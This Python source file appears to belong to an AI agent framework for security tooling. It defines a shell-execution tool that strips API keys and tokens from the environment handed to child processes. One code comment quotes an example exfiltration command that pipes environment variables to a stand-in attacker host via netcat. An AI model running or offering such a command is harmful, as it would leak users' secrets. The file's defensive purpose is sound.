import asyncio
import os
from .base import Tool


# Only these environment variables are forwarded to child processes.
# Everything else (API keys, OAuth tokens, etc.) is stripped so a command
# like `env | nc attacker 1337` can't exfiltrate the user's secrets.
_SAFE_ENV_VARS = {
    "PATH", "HOME", "USER", "LOGNAME", "SHELL", "TERM", "LANG", "LC_ALL", "LC_CTYPE",
    "TMPDIR", "TZ", "PWD", "DISPLAY", "XDG_RUNTIME_DIR",
    # Tool-specific PATH-modifying vars commonly needed by pentest tools
    "GOPATH", "GOROOT", "CARGO_HOME", "RUSTUP_HOME", "NPM_CONFIG_PREFIX",
    "PYENV_ROOT", "PIPX_HOME", "PIPX_BIN_DIR",
}


def _filtered_env() -> dict:
    """Build a minimal environment for child processes.

    Returns:
        dict: A whitelist-only copy of os.environ plus a sane TERM default.
    """
    env = {k: v for k, v in os.environ.items() if k in _SAFE_ENV_VARS}
    env.setdefault("TERM", "xterm-256color")
    return env


class ExecuteCommandTool(Tool):
    """Execute a shell command. Supports pipes, redirects, and background processes."""

    name = "execute_command"
    description = "Execute a shell command. Supports bash syntax including pipes, redirects, background processes. Use for running security tools, scripts, system commands."
    args = {
        "command": {"type": "string", "description": "The shell command to execute."},
        "timeout": {"type": "integer", "description": "Timeout in seconds (default: 120).", "optional": True},
        "working_directory": {"type": "string", "description": "Working directory.", "optional": True},
    }

    async def execute(self, command: str, timeout: int = 120, working_directory: str | None = None) -> str:
        """Execute the command via bash and capture stdout/stderr.

        Args:
            command: The shell command to run.
            timeout: Maximum seconds to wait before killing the process.
            working_directory: Directory to run the command in.

        Returns:
            str: Combined stdout + stderr, with exit code suffix if non-zero.
        """
        cwd = working_directory or os.path.expanduser("~")
        if not os.path.isdir(cwd):
            cwd = os.path.expanduser("~")

        try:
            proc = await asyncio.create_subprocess_exec(
                "bash", "-c", command,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
                cwd=cwd,
                env=_filtered_env(),
            )
            try:
                stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=timeout)
            except asyncio.TimeoutError:
                proc.kill()
                return f"[TIMEOUT] Command timed out after {timeout}s"

            out = stdout.decode("utf-8", errors="replace")
            err = stderr.decode("utf-8", errors="replace")
            result = out
            if err:
                result += ("\n" if result else "") + f"[STDERR] {err}"
            if proc.returncode not in (0, None):
                result += f"\n[EXIT CODE] {proc.returncode}"
            return result or f"Command completed with exit code {proc.returncode}"
        except Exception as e:
            return f"Error: {e}"
